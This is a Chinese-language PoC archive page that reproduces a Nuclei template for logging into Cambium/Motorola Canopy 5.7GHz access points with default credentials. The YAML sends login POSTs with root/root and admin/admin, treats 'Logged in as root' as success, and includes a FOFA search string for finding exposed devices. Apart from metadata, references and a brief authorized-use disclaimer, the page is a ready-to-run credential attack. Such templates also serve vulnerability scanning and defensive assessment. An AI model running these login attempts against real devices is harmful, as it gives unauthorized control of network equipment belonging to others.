---
title: 'cambium-networks-default-login: Canopy 5.7GHz Access Point - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Canopy 5.7GHz Access Point
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cambium-networks/cambium-networks-default-login.yaml
biupoc_url: https://poc.biu.life/ti/xFf7H9uZgS9Iyz8Uj1JiXDmEtHKDuvWWefkjV57XHmsgmefP8PCew74hbJhthAM7vM736PHgkvDL0rravV_SNYr3WQs9qvM0Alp4HDJADQfEZ4sVYVuwbdBgoDc
references:
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/cambium-networks/cambium-networks-default-login.yaml
- https://www.cambiumnetworks.com/wp-content/uploads/PMP-450-Series-Configuration-Guide-System-Release-22.0.pdf
- https://community.cambiumnetworks.com/t/ip-addressing/26075
- https://www.cambiumnetworks.com/wp-content/uploads/2019/01/PMP-450-Series-QSG_pmp-2386_001v001.pdf
- https://fcc.report/FCC-ID/QWP50450I/2619781.pdf
- https://www.manualslib.com/manual/1662141/Cambium-Networks-Ptp-450-Series.html
---

# cambium-networks-default-login: Canopy 5.7GHz Access Point - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/xFf7H9uZgS9Iyz8Uj1JiXDmEtHKDuvWWefkjV57XHmsgmefP8PCew74hbJhthAM7vM736PHgkvDL0rravV_SNYr3WQs9qvM0Alp4HDJADQfEZ4sVYVuwbdBgoDc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Canopy 5.7GHz Access Point
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Cambium Networks / Motorola Canopy 5750AP ADVANTAGE Access Point 5.7GHz login credentials were discovered.

## PoC

```yaml
id: cambium-networks-default-login

info:
  name: Canopy 5.7GHz Access Point - Default Login
  author: defektive
  severity: high
  description: |
    Cambium Networks / Motorola Canopy 5750AP ADVANTAGE Access Point 5.7GHz login credentials were discovered.
  metadata:
    verified: true
    max-request: 2
    fofa-query: "title=\"Welcome to Canopy\""
  tags: default-login,cambium,canopy,vuln

http:
  - raw:
      - |
        POST /login.cgi  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        &Session=0&CanopyUsername={{username}}&CanopyPassword={{password}}&login=Login&webguisubmit=submit

    attack: pitchfork
    payloads:
      username:
        - root
        - admin
      password:
        - root
        - admin

    stop-at-first-match: true
    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Logged in as root"

      - type: status
        status:
          - 200
# digest: 4b0a00483046022100b83ca69209d73a9249b8d655d5bf28060a8771e36f47e24119160712d94b621e02210096bb422927a65d3dbf5aad15d0b8a648b3c3ead5f1f2e5018021fb890baafa93:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cambium-networks-default-login-canopy-5-7ghz-access-point-default-login.yaml`](../../pocs/2025/2025_cambium-networks-default-login-canopy-5-7ghz-access-point-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/cambium-networks/cambium-networks-default-login.yaml
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/cambium-networks/cambium-networks-default-login.yaml
- https://www.cambiumnetworks.com/wp-content/uploads/PMP-450-Series-Configuration-Guide-System-Release-22.0.pdf
- https://community.cambiumnetworks.com/t/ip-addressing/26075
- https://www.cambiumnetworks.com/wp-content/uploads/2019/01/PMP-450-Series-QSG_pmp-2386_001v001.pdf
- https://fcc.report/FCC-ID/QWP50450I/2619781.pdf
- https://www.manualslib.com/manual/1662141/Cambium-Networks-Ptp-450-Series.html
